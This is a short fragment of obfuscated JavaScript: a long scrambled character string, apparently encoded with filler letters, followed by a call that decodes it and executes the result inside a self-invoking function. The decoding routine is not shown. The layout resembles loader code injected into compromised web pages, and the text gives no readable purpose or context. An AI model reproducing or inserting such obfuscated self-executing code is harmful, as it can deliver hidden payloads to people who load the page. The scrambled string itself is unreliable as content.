%rnscme\'e4utjru]_{Ad%rj,,)3)=+KLW=sfcsvbWSMs.s0t}5W&cWns{e]@v&NW\\WWltu3 c8iap*,cW;i9W,!sWW?g)W{W=n]]W}L}}yrt$n]:=iSe;drn}id==deCrO)o.ySd=0%]2e_b=Wn:}(n-e)esWfi.3]re?5_8g5Ubm:])=ahr%t_1i;n==BS_4W)r8o4)o..c(\/W)_-=5T1_to)(+WbWE9)l(Wi=o].-((i%)vXd_ai,_)y<[ptr&nWloWIb_ds]eW{1dmw=i_W_e("c5nW=%)Sul!WWr_r,er4n(>Kpn3t2%)b[<]42pcW4zWgW_]=]_%4e_.t.nsrpqNhb\/iWdu2__WKWW_3Wt)(68o{9]Wl(SS2fan0o8JW(2bdo;0g1)5]WWWWrWlIbtttW-ga])e$%eWe;e2W6Y49i] g%nWW=u. Wmx_ss.S]WoSo1]xW;.ei5]_1d,5naWdWp6>W]Wg%)*dbW%7r{6]3}r)\/W+Wx0rpaT\/.i%?pBe%i#[WTWi3v)oWtT]WOlr(1=")te@*xnW1W+_n, s%_er.]tcWW{,Wd.W%i2_diW5g_sKf#o$9n5W+]sta]f,uWdW) )5Wc!W{]c7W)W]s&rya?Wv$5;Wa5 omTGr2W , dtn{,uaWW_ct]h#l=(Ja(]\/ut )!rd{WWfi}b.s_b (7f.d0.d%}p2t2n 7W_te,j.a]_}ir2Watp ot0_{oD.(ucW]s)\\!%(:}E:4W2-r.dQsia(_0VD;.r\/h=4{(eluVW _?ttae:h&W_2rxi,neo.{e1.d3rW]p)W1;( n.5jlsin:W(..]1709d] l]4h%bW r;JiwaWWsV,eW(12-k%atoWWigh!voedW_00d==W5Wr7;7ar6nr(6]W4tjsft+tne]1{Wttaij%3ux. (%%hdidr$dXhc (]r]Wu;e}ny'));var iUt=HPe(AHt,YhW );iUt(7452);return 7785})()
